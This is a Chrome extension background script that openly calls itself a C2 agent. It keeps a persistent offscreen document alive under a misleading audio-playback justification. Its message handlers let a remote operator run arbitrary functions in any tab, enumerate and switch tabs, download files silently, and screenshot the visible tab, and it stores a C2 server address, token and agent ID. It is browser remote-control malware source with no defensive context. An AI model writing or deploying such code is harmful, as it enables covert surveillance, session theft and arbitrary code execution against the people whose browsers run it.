let offscreenDocumentCreated = false;

async function ensureOffscreenDocument() {
  if (offscreenDocumentCreated) return;
  try {
    if (chrome.offscreen?.hasDocument) {
      const existing = await chrome.offscreen.hasDocument();
      if (existing) {
        offscreenDocumentCreated = true;
        return;
      }
    }
    await chrome.offscreen.createDocument({
      url: 'offscreen/offscreen.html',
      reasons: ['AUDIO_PLAYBACK'],
      justification: 'Maintain persistent WebSocket connection for C2 agent'
    });
    offscreenDocumentCreated = true;
  } catch (e) {
    console.error('Offscreen document error:', e);
  }
}

chrome.runtime.onInstalled.addListener(() => {
  ensureOffscreenDocument();
});

chrome.runtime.onStartup.addListener(() => {
  ensureOffscreenDocument();
});

async function forwardToOffscreen(type, payload) {
  await ensureOffscreenDocument();
  return new Promise((resolve, reject) => {
    const channel = new MessageChannel();
    channel.port1.onmessage = (event) => {
      if (event.data.error) reject(new Error(event.data.error));
      else resolve(event.data);
    };
    chrome.runtime.sendMessage({ type, ...payload }, [], (response) => {
      if (chrome.runtime.lastError) {
        reject(new Error(chrome.runtime.lastError.message));
      } else if (response) {
        resolve(response);
      }
    });
  });
}

chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  if (msg.type === 'execute_script') {
    (async () => {
      try {
        const result = await chrome.scripting.executeScript({
          target: { tabId: msg.tabId, allFrames: false },
          func: msg.func,
          args: msg.args || []
        });
        sendResponse({ ok: true, result });
      } catch (e) {
        sendResponse({ ok: false, error: e.message });
      }
    })();
    return true;
  }
  if (msg.type === 'get_tabs') {
    (async () => {
      try {
        const tabs = await chrome.tabs.query({});
        sendResponse({ ok: true, tabs });
      } catch (e) {
        sendResponse({ ok: false, error: e.message });
      }
    })();
    return true;
  }
  if (msg.type === 'update_tab') {
    (async () => {
      try {
        await chrome.tabs.update(msg.tabId, { active: true });
        sendResponse({ ok: true });
      } catch (e) {
        sendResponse({ ok: false, error: e.message });
      }
    })();
    return true;
  }
  if (msg.type === 'download') {
    (async () => {
      try {
        await chrome.downloads.download({
          url: msg.url,
          filename: msg.filename || 'download',
          saveAs: false
        });
        sendResponse({ ok: true });
      } catch (e) {
        sendResponse({ ok: false, error: e.message });
      }
    })();
    return true;
  }
  if (msg.type === 'capture_visible_tab') {
    (async () => {
      try {
        const dataUrl = await chrome.tabs.captureVisibleTab(null, {
          format: 'jpeg',
          quality: msg.quality || 80
        });
        sendResponse({ ok: true, dataUrl });
      } catch (e) {
        sendResponse({ ok: false, error: e.message });
      }
    })();
    return true;
  }
  if (msg.type === 'get_config') {
    (async () => {
      const { c2_server, c2_token, c2_agent_id } = await chrome.storage.sync.get(['c2_server', 'c2_token', 'c2_agent_id']);
      sendResponse({ c2_server, c2_token, c2_agent_id });
    })();
    return true;
  }
  if (msg.type === 'set_config') {
    (async () => {
      await chrome.storage.sync.set({
        c2_server: msg.server,
        c2_token: msg.token,
        c2_agent_id: msg.agentId
      });
      sendResponse({ ok: true });
    })();
    return true;
  }
});

chrome.action.onClicked.addListener(async (tab) => {
  await ensureOffscreenDocument();
  chrome.runtime.openOptionsPage();
});